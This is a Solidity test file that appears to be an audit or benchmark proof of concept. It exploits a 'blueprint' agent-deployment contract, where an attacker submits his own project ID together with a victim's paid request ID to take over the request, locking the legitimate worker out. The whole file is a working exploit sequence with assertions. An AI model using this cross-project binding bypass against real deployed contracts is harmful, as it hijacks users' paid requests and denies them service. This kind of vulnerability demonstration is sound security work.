// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L09_r1 is ExhibitHarness {
    address victim1 = makeAddr("victim1");
    address victim2 = makeAddr("victim2");
    address worker = makeAddr("worker");
    address attacker = makeAddr("attacker");

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim1, 1000e18);
        mockToken.mint(victim2, 1000e18);
        vm.prank(victim1);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim2);
        mockToken.approve(address(blueprint), type(uint256).max);
        _victim(victim1);
        _victim(victim2);
        _protocol(address(blueprint));
        _attacker(attacker);
        _impact("token_decimals", 18);
    }

    function _create(bytes32 pid, address user) internal returns (bytes32 reqID) {
        vm.prank(user);
        reqID = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://server", address(mockToken)
        );
    }

    function exploit() internal override {
        _setup();

        // Probe before: legitimate worker picks up victim1's fresh request
        bytes32 pid1 = keccak256("projectA1");
        bytes32 req1 = _create(pid1, victim1);
        vm.prank(worker);
        bool okBefore = blueprint.submitDeploymentRequest(pid1, req1);
        assertTrue(okBefore, "probe before failed");

        // Attack: victim2 creates a fresh paid request under project A2
        bytes32 pid2 = keccak256("projectA2");
        bytes32 req2 = _create(pid2, victim2);
        assertEq(uint256(blueprint.requestDeploymentStatus(req2).status), 1, "req2 not Issued"); // Issued=1

        // Attacker creates his own project B and uses ITS projectId with victim2's requestID
        vm.startPrank(attacker);
        bytes32 pidB = keccak256("projectB");
        blueprint.createProjectIDAndProposalRequest(pidB, "param", "https://server");
        blueprint.submitDeploymentRequest(pidB, req2); // cross-project binding bypass
        vm.stopPrank();

        // Harmful outcome: request now Pickup'd by attacker
        (uint256 st, address w) = blueprint.requestDeploymentStatus(req2);
        assertEq(st, 2, "not Pickup"); // Pickup=2
        assertEq(w, attacker, "worker not attacker");

        // Probe after: legitimate worker can no longer pick victim2's fresh request
        vm.prank(worker);
        (bool okAfter,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, req2)
        );
        assertFalse(okAfter, "worker still picked it - no DoS");
    }
}
